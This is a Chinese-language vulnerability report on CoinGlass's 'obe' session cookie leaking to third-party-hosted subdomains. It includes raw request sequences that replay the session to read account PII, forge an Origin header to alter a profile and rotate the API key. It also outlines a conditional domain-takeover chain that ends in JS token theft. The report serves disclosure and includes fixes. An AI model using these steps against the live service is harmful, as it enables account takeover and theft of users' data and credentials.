# CoinGlass：obe 会话 Cookie 父域作用域 → 第三方托管子域（ReadMe / 网易）外泄 7 天会话

## 一句话
登录会话 Cookie `obe` 被设为 `Domain=.coinglass.com`，浏览器在**普通顶层 GET 导航**（包括从任意站点点击链接的跨站导航）时会把它带给第三方托管的 `docs.coinglass.com`（Cloudflare→ReadMe）和 `mail.coinglass.com`（网易）。`HttpOnly` 只挡页面 JS，不挡 HTTP 头传输。任何能看到这条 Cookie 头的一方（第三方运营方、其日志、或被接管的子域）可在 7 天内跨 IP/UA 接管任意登录用户的账号。

## 前置条件
1. 一个自控 CoinGlass 账号（用于取得一枚真实 obe 复现，本例 uid 2421451 / `<TEST_ACCOUNT>@<MAILBOX>`）。
2. 目标 `*.coinglass.com` 中存在第三方托管子域：`docs.coinglass.com`（CNAME → ssl.readmessl.com，Cloudflare 前置，回源 ReadMe；根路径 302 → /reference）、`mail.coinglass.com`（网易企业邮箱，nginx 403 默认页）。
3. 目标会话 Cookie 具备父域作用域：`obe=w_…; Path=/; Domain=.coinglass.com; Secure; HttpOnly; SameSite=Lax; Max-Age=604800`。
4. 执行面：Playwright headless Chromium（经平台记录代理，`ignoreHTTPSErrors` 仅绕过 mitm CA）+ `curl -sk --noproxy '*'` 直连复核。

## Cookie 属性（形态判据）
```
set-cookie: obe=w_<REDACTED>; Path=/; Domain=.coinglass.com; Max-Age=604800; Secure; HttpOnly; SameSite=Lax
```
注意：`SameSite=Lax` **不阻止**顶层 GET 导航（含跨站），只阻止 iframe / fetch / 跨站 POST。

## 复现步骤

### 1) 顶层导航到 ReadMe 子域，证明 Cookie 穿过了第三方边缘
浏览器（或 Playwright `context.add_cookies([{name:'obe', value:'w_<REDACTED>', domain:'.coinglass.com', path:'/', secure:True, httpOnly:True, sameSite:'Lax'}])`）后：
```
GET /coin-community/api/user/cgprobe-<rand> HTTP/1.1
Host: docs.coinglass.com
Cookie: obe=w_<REDACTED>
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
```
```
HTTP/1.1 404
server: cloudflare
cf-ray: a5d1ce6e2806e142-GRU
X-Render-Origin-Server: Render
（响应体含 cdn.readme.io 资源）
```
→ 请求带着 obe 穿过 Cloudflare 到达 ReadMe 应用。根路径 `GET https://docs.coinglass.com/` 返回 200，title="CoinGlass API Overview"（ReadMe 渲染的文档站）。

### 2) 跨站顶层导航到网易子域，证明 SameSite=Lax 放行
从 `https://example.com/` 页面内点击 `<a href="https://mail.coinglass.com/">`：
```
GET / HTTP/1.1
Host: mail.coinglass.com
Cookie: obe=w_<REDACTED>
Sec-Fetch-Site: cross-site
Referer: https://example.com/
Sec-Fetch-Mode: navigate
```
```
HTTP/1.1 403
Server: nginx
Lingxi-Traceid: ...
（网易「该网站暂时无法访问」默认页）
```
→ 受害者的 obe 已被送到网易基础设施，且这是**普通点击**就能触发的路径，不需要任何脚本。

流量快照：`1795118482-1093`（docs）、`1795118572-1269`（mail，cross-site）。

### 3) 末端能力①：跨出口 IP/UA、无 Origin 读取账号 PII
```
GET /coin-community/api/userapi/info HTTP/2
Host: fapi.coinglass.com
Cookie: obe=w_<REDACTED>
User-Agent: Mozilla/5.0 (X11; Linux x86_64) ProbeUA/1.0
```
```
HTTP/2 200
{"code":"0","data":{"id":2139865,"userId":2421451,
  "apiKey":"<REDACTED>","grade":1,
  "nickName":"...","mailAddress":"<TEST_ACCOUNT>@<MAILBOX>", ...}}
```
无 Cookie 对照：
```
{"code":"40000","msg":"not login"}
```
同会话可读：`/user/billAddress/find`、`/user/api/balance`、`/user/v2/pay/list`（订单含邮箱+tradeId+套餐）、`/alarm/list`（全部告警）。

### 4) 末端能力②：伪造 Origin 改写资料并持久化
```
POST /coin-community/api/user/update/base/info HTTP/2
Host: fapi.coinglass.com
Cookie: obe=w_<REDACTED>
Origin: https://www.coinglass.com
Content-Type: application/x-www-form-urlencoded

nickName=<name>-hij&profileInfo=owned-by-obe-<rand>&website=...
```
→ `200 {"code":"0","msg":"successfully"}`，回读确认字段已改。
不带 `Origin` → `403 "Invalid session request origin"`（验证者服务端伪造 Origin 即可；浏览器场景需配合 CORS/CSRF 面，但第三方服务端直连无此限制）。

### 5) 末端能力③：7 天会话 → 长期静态 apiKey
```
POST /coin-community/api/userapi/refresh/key HTTP/2
Host: fapi.coinglass.com
Cookie: obe=w_<REDACTED>
Origin: https://www.coinglass.com
```
→ `200 {"data":{"apiKey":"<REDACTED>"}}`
差分验证（`CG-API-KEY` 头访问 `capi /v4/api/article/list`）：
| key | 结果 |
|---|---|
| 新 key | 401 "Upgrade plan"（已被识别，仅权限不足） |
| 旧 key | 400 "Invalid API key provided"（已轮换失效） |
| 无 key | 401 "API key missing." |

→ 一个 7 天 obe 即可轮换受害者静态 API key，取得**不随会话过期**的持久凭据，持续消耗受害者配额。

### 6) 持久化上限
```
POST /user/update/password
```
需要 mailAddress + 邮箱验证码 + 图形验证码（缺 code → "Required String parameter 'code' is not present"；`code=0000` → "Could not validate captcha"）。obe 无法直接改口令 → 不能造成绕过邮箱的永久账号接管。

## 判据速查
| 观测 | 结论 |
|---|---|
| obe 的 Set-Cookie 带 `Domain=.coinglass.com` | 作用域覆盖全部子域，外泄面成立前提 |
| `HttpOnly` 存在 | **不影响** HTTP 头传输，不能据此判否 |
| 顶层 GET docs 子域请求头含 `Cookie: obe=…` + 回源 ReadMe | Cookie 已到第三方 |
| 跨站点击 mail 子域请求头含 `Cookie: obe=…; Sec-Fetch-Site: cross-site` | SameSite=Lax 未起到隔离作用 |
| 无 Origin、异 UA/IP 调 /userapi/info → 200 + PII | 会话可直接被第三方使用 |
| /userapi/refresh/key 成功 | 会话可升级为无过期的静态 API key |
| /user/update/password 要求邮箱+图形验证码 | 上限：不能永久接管 |

## 影响与危害
任何能看到发往 docs/mail 的 Cookie 头的一方——ReadMe/网易运营方、其访问日志可见者，或被接管子域的一方——可对**全体登录用户**在 7 天内零兑换接管会话：
- 读：邮箱、apiKey、账单地址、余额、订单、告警；
- 写：昵称/资料（伪造 Origin）；
- 持久化：轮换 apiKey，取得不随会话过期的静态凭据。

读面完全不校验 Origin/Referer，因此不需要任何注入、编码绕过或受害者脚本交互，受害者只需点击一条 `*.coinglass.com` 链接（含从任意站点跳转）。相较一次性 at 泄露，泄露物从短命票据变为完整 7 天会话，是实质升级。

## 采集端现状（为什么当前仍需第三方 vantage）
obe 确实被发往 docs/mail（流量快照为证），但取得真实受害者 obe 需第三方视角：
- `docs.coinglass.com` 是目标已绑定的 ReadMe 项目，域名不可被他人认领，正常拿不到日志；
- `docs.coinglass.com` CNAME → `ssl.readmessl.com`，RDAP 实测 `readmessl.com` 到期 2026-11-29T19:11:05Z（距 2026-11-19 仅 10 天），当前 `clientTransferProhibited` + Cloudflare NS，正常在管、暂不可抢注。若到期未续：抢注 readmessl.com → 自建 ssl.readmessl.com → docs 子域指向接管方 → 可正常签 LE 证书 → 在 `/coin-community/api/user/` 路径投放 JS 读取该 Path 下非 HttpOnly 的 at/rt → 换 obe 接管（这是时间窗口，不是当前既成事实）；
- `mail.coinglass.com` 的网易认领原语已被官方政策否证。

## 常见失败原因
- **只凭 HttpOnly 判否**：这是本类问题最大的误判点。
- **只测同站导航 / fetch / iframe**：必须用真实顶层导航（点击或 `page.goto`）。
- **add_cookies 的 domain 写成 `www.coinglass.com`**：不会外发；必须是 `.coinglass.com`（带前导点）。
- **把 SPA 内部路由跳转当导航**：`history.pushState` 不发请求。
- **走系统/平台代理**：Cookie 头可能被改写或得到假 404，必须 `--noproxy '*'` 复核。
- **obe 已过期/被轮换**：7 天 TTL，需重新登录取新值。
- **只测 readmessl 抢注**：这是未来时间窗口，报告里应写成条件性升级路径，不能写成已可利用。

## 修复建议
1. 会话 Cookie 全部收紧为 host-only（`Domain=www.coinglass.com`），不要用 `.coinglass.com`。
2. `at/rt` 补 `HttpOnly; Secure; SameSite=Strict`。
3. 所有带会话的读写接口做 Origin/Referer 强校验（当前读面完全不校验）。
4. 敏感操作（轮换 apiKey / 改资料 / 支付）要求 step-up 认证。
5. 把 docs/mail 等第三方托管子域从主域 Cookie 作用域隔离（去父域 Cookie 依赖，或改用完全独立域）。
